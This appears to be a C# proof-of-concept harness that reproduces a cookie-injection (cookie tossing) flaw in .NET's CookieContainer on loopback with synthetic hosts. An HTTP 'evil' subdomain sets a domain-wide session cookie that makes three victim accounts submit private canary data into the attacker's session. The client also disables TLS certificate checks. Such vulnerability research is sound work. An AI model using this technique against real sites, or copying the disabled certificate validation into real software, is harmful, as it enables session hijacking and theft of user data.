using System.Collections.Concurrent;
using System.Diagnostics;
using System.Net;
using System.Net.Http;
using System.Net.Security;
using System.Net.Sockets;
using System.Runtime.InteropServices;
using System.Security.Cryptography;
using System.Security.Cryptography.X509Certificates;

if (args.Length != 3 || !int.TryParse(args[1], out int httpPort) || !int.TryParse(args[2], out int httpsPort))
{
    Console.Error.WriteLine("usage: CookieContainerR4MultiInstance <instance> <http-port> <https-port>");
    return 2;
}

string instance = args[0].Trim().ToLowerInvariant();
if (instance is not ("alpha" or "beta"))
{
    Console.Error.WriteLine("instance must be alpha or beta");
    return 2;
}

string instanceUpper = instance.ToUpperInvariant();
string parentDomain = $"{instance}.example.test";
string attackerSessionId = $"{instance}-attacker";
string[] victimSessionIds =
[
    $"{instance}-victim-a",
    $"{instance}-victim-b",
    $"{instance}-victim-c",
];
string[] privateCanaries =
[
    $"PRIVATE-{instanceUpper}-A",
    $"PRIVATE-{instanceUpper}-B",
    $"PRIVATE-{instanceUpper}-C",
];

Console.WriteLine($"INSTANCE={instance}");
Console.WriteLine($"PROCESS_ID={Environment.ProcessId}");
Console.WriteLine($"RUNTIME={RuntimeInformation.FrameworkDescription}");
Console.WriteLine($"OS={RuntimeInformation.OSDescription}");
Console.WriteLine($"HTTP_PORT={httpPort}");
Console.WriteLine($"HTTPS_PORT={httpsPort}");
Console.WriteLine($"PARENT_DOMAIN={parentDomain}");

using RSA certificateKey = RSA.Create(2048);
var certificateRequest = new CertificateRequest(
    $"CN=a.{parentDomain}",
    certificateKey,
    HashAlgorithmName.SHA256,
    RSASignaturePadding.Pkcs1);
using X509Certificate2 ephemeralCertificate = certificateRequest.CreateSelfSigned(
    DateTimeOffset.UtcNow.AddMinutes(-5),
    DateTimeOffset.UtcNow.AddDays(1));
byte[] certificateBytes = ephemeralCertificate.Export(X509ContentType.Pkcs12, "synthetic");
using X509Certificate2 certificate = X509CertificateLoader.LoadPkcs12(
    certificateBytes,
    "synthetic",
    X509KeyStorageFlags.Exportable | X509KeyStorageFlags.UserKeySet);

var builder = WebApplication.CreateSlimBuilder(args);
builder.Logging.ClearProviders();
builder.WebHost.ConfigureKestrel(options =>
{
    options.Listen(IPAddress.Loopback, httpPort);
    options.Listen(IPAddress.Loopback, httpsPort, listen => listen.UseHttps(certificate));
});

var app = builder.Build();
var sessions = new ConcurrentDictionary<string, Session>(StringComparer.Ordinal)
{
    [victimSessionIds[0]] = new Session($"{instance}-victim-a"),
    [victimSessionIds[1]] = new Session($"{instance}-victim-b"),
    [victimSessionIds[2]] = new Session($"{instance}-victim-c"),
    [attackerSessionId] = new Session($"{instance}-attacker"),
};
var observations = new ConcurrentQueue<string>();

app.Run(async context =>
{
    string path = context.Request.Path.Value ?? "/";
    string host = context.Request.Host.Host;
    string cookieHeader = context.Request.Headers.Cookie.ToString();

    if (path == "/reach-login-victim")
    {
        int index = HostIndex(host, parentDomain);
        context.Response.Cookies.Append("sid", victimSessionIds[index], new CookieOptions
        {
            Path = "/",
            Secure = true,
            HttpOnly = true,
        });
        await context.Response.WriteAsync($"logged-{victimSessionIds[index]}");
        return;
    }

    if (path == "/reach-login-attacker")
    {
        context.Response.Cookies.Append("sid", attackerSessionId, new CookieOptions
        {
            Path = "/",
            Secure = true,
            HttpOnly = true,
        });
        await context.Response.WriteAsync($"logged-{attackerSessionId}");
        return;
    }

    if (path == "/evil-reach-inject")
    {
        if (!string.Equals(host, $"evil.{parentDomain}", StringComparison.OrdinalIgnoreCase))
        {
            context.Response.StatusCode = StatusCodes.Status400BadRequest;
            await context.Response.WriteAsync("wrong-evil-host");
            return;
        }

        context.Response.Headers.SetCookie =
            $"sid={attackerSessionId}; Domain={parentDomain}; Path=/; Secure; HttpOnly";
        await context.Response.WriteAsync($"injected-{attackerSessionId}");
        return;
    }

    if (path == "/reach-submit")
    {
        string selected = context.Request.Cookies["sid"] ?? "<missing>";
        string data = context.Request.Query["data"].ToString();
        observations.Enqueue($"instance={instance};host={host};cookies={cookieHeader};selected={selected};data={data}");
        if (!sessions.TryGetValue(selected, out Session? session))
        {
            context.Response.StatusCode = StatusCodes.Status401Unauthorized;
            await context.Response.WriteAsync("unauthorized");
            return;
        }

        session.Inbox.Add(data);
        await context.Response.WriteAsync(
            $"instance={instance};host={host};owner={session.Owner};stored={data};selected={selected}");
        return;
    }

    if (path == "/reach-read")
    {
        string selected = context.Request.Cookies["sid"] ?? "<missing>";
        if (!sessions.TryGetValue(selected, out Session? session))
        {
            context.Response.StatusCode = StatusCodes.Status401Unauthorized;
            await context.Response.WriteAsync("unauthorized");
            return;
        }

        await context.Response.WriteAsync(
            $"instance={instance};owner={session.Owner};inbox={string.Join(',', session.Inbox)};selected={selected}");
        return;
    }

    context.Response.StatusCode = StatusCodes.Status404NotFound;
    await context.Response.WriteAsync("not-found");
});

await app.StartAsync();
try
{
    Func<SocketsHttpConnectionContext, CancellationToken, ValueTask<Stream>> connect =
        async (context, cancellationToken) =>
        {
            var tcp = new TcpClient();
            await tcp.ConnectAsync(IPAddress.Loopback, context.DnsEndPoint.Port, cancellationToken);
            return tcp.GetStream();
        };
    var ssl = new SslClientAuthenticationOptions
    {
        RemoteCertificateValidationCallback = static (_, _, _, _) => true,
    };

    Uri[] appHosts =
    [
        new Uri($"https://a.{parentDomain}:{httpsPort}"),
        new Uri($"https://b.{parentDomain}:{httpsPort}"),
        new Uri($"https://c.{parentDomain}:{httpsPort}"),
    ];
    var evilHttp = new Uri($"http://evil.{parentDomain}:{httpPort}");

    using var controlHandler = CreateHandler(connect, ssl);
    using var controlClient = new HttpClient(controlHandler);
    for (int i = 0; i < appHosts.Length; i++)
    {
        await controlClient.GetStringAsync(new Uri(appHosts[i], "/reach-login-victim"));
    }

    string[] controlBodies = new string[3];
    for (int i = 0; i < appHosts.Length; i++)
    {
        controlBodies[i] = await controlClient.GetStringAsync(
            new Uri(appHosts[i], $"/reach-submit?data=CONTROL-{instanceUpper}-{(char)('A' + i)}"));
    }

    bool controlIsolationPass =
        controlBodies[0].Contains($"owner={instance}-victim-a", StringComparison.Ordinal) &&
        controlBodies[1].Contains($"owner={instance}-victim-b", StringComparison.Ordinal) &&
        controlBodies[2].Contains($"owner={instance}-victim-c", StringComparison.Ordinal) &&
        sessions[attackerSessionId].Inbox.Count == 0;

    foreach (string victimSessionId in victimSessionIds)
    {
        sessions[victimSessionId].Inbox.Clear();
    }

    using var attackHandler = CreateHandler(connect, ssl);
    using var attackClient = new HttpClient(attackHandler);
    for (int i = 0; i < appHosts.Length; i++)
    {
        await attackClient.GetStringAsync(new Uri(appHosts[i], "/reach-login-victim"));
    }

    string[] beforeHeaders = appHosts
        .Select(attackHandler.CookieContainer.GetCookieHeader)
        .ToArray();

    string injectBody = await attackClient.GetStringAsync(new Uri(evilHttp, "/evil-reach-inject"));

    string[] afterHeaders = appHosts
        .Select(attackHandler.CookieContainer.GetCookieHeader)
        .ToArray();

    string[] attackBodies = new string[3];
    for (int i = 0; i < appHosts.Length; i++)
    {
        attackBodies[i] = await attackClient.GetStringAsync(
            new Uri(appHosts[i], $"/reach-submit?data={privateCanaries[i]}"));
    }

    using var attackerReadHandler = CreateHandler(connect, ssl);
    using var attackerReadClient = new HttpClient(attackerReadHandler);
    await attackerReadClient.GetStringAsync(new Uri(appHosts[0], "/reach-login-attacker"));
    string attackerReadback = await attackerReadClient.GetStringAsync(new Uri(appHosts[0], "/reach-read"));

    bool hostOnlyBaselinesPresent = beforeHeaders.Select((header, index) =>
        header.Contains($"sid={victimSessionIds[index]}", StringComparison.Ordinal) &&
        !header.Contains(attackerSessionId, StringComparison.Ordinal)).All(static value => value);

    bool duplicateHeadersPresent = afterHeaders.Select((header, index) =>
        CountCookieName(header, "sid") == 2 &&
        header.Contains($"sid={victimSessionIds[index]}", StringComparison.Ordinal) &&
        header.Contains($"sid={attackerSessionId}", StringComparison.Ordinal)).All(static value => value);

    bool allSelectedAttacker = attackBodies.All(body =>
        body.Contains($"owner={instance}-attacker", StringComparison.Ordinal) &&
        body.Contains($"selected={attackerSessionId}", StringComparison.Ordinal));

    bool attackerHasAllPrivate = privateCanaries.All(canary =>
        attackerReadback.Contains(canary, StringComparison.Ordinal));

    bool victimsHaveNoPrivate = victimSessionIds.All(victimSessionId =>
        sessions[victimSessionId].Inbox.Count == 0);

    bool oneInjectionMultiAccountPass =
        controlIsolationPass &&
        hostOnlyBaselinesPresent &&
        injectBody == $"injected-{attackerSessionId}" &&
        duplicateHeadersPresent &&
        allSelectedAttacker &&
        attackerHasAllPrivate &&
        victimsHaveNoPrivate;

    Console.WriteLine($"CONTROL_ISOLATION_PASS={controlIsolationPass}");
    Console.WriteLine($"HOST_ONLY_BASELINES_PRESENT={hostOnlyBaselinesPresent}");
    for (int i = 0; i < appHosts.Length; i++)
    {
        Console.WriteLine($"BEFORE_{(char)('A' + i)}={Quote(beforeHeaders[i])}");
        Console.WriteLine($"AFTER_{(char)('A' + i)}={Quote(afterHeaders[i])}");
        Console.WriteLine($"ATTACK_{(char)('A' + i)}={Quote(attackBodies[i])}");
    }
    Console.WriteLine($"INJECT_BODY={Quote(injectBody)}");
    Console.WriteLine($"DUPLICATE_HEADERS_PRESENT={duplicateHeadersPresent}");
    Console.WriteLine($"ATTACKER_READBACK={Quote(attackerReadback)}");
    Console.WriteLine($"ALL_SELECTED_ATTACKER={allSelectedAttacker}");
    Console.WriteLine($"ATTACKER_HAS_ALL_PRIVATE={attackerHasAllPrivate}");
    Console.WriteLine($"VICTIMS_HAVE_NO_PRIVATE={victimsHaveNoPrivate}");
    Console.WriteLine($"ONE_INJECTION_MULTI_ACCOUNT_PASS={oneInjectionMultiAccountPass}");
    foreach (string observation in observations)
    {
        Console.WriteLine($"OBSERVATION={observation}");
    }
    Console.WriteLine($"R4_INSTANCE_PASS={oneInjectionMultiAccountPass}");

    if (!oneInjectionMultiAccountPass)
    {
        throw new InvalidOperationException(
            $"CookieContainer R4 validation failed for {instance}.");
    }
}
finally
{
    await app.StopAsync();
}

return 0;

static SocketsHttpHandler CreateHandler(
    Func<SocketsHttpConnectionContext, CancellationToken, ValueTask<Stream>> connect,
    SslClientAuthenticationOptions ssl) =>
    new()
    {
        UseCookies = true,
        CookieContainer = new CookieContainer(),
        AllowAutoRedirect = false,
        ConnectCallback = connect,
        SslOptions = ssl,
    };

static int HostIndex(string host, string parentDomain) => host switch
{
    var value when string.Equals(value, $"a.{parentDomain}", StringComparison.OrdinalIgnoreCase) => 0,
    var value when string.Equals(value, $"b.{parentDomain}", StringComparison.OrdinalIgnoreCase) => 1,
    var value when string.Equals(value, $"c.{parentDomain}", StringComparison.OrdinalIgnoreCase) => 2,
    _ => throw new InvalidOperationException($"Unexpected host: {host}"),
};

static int CountCookieName(string header, string name) =>
    header.Split(
            ';',
            StringSplitOptions.TrimEntries |
            StringSplitOptions.RemoveEmptyEntries)
        .Count(part => part.StartsWith(name + "=", StringComparison.Ordinal));

static string Quote(string value) =>
    $"\"{value.Replace("\"", "\\\"")}\"";

sealed class Session(string owner)
{
    public string Owner { get; } = owner;
    public List<string> Inbox { get; } = [];
}
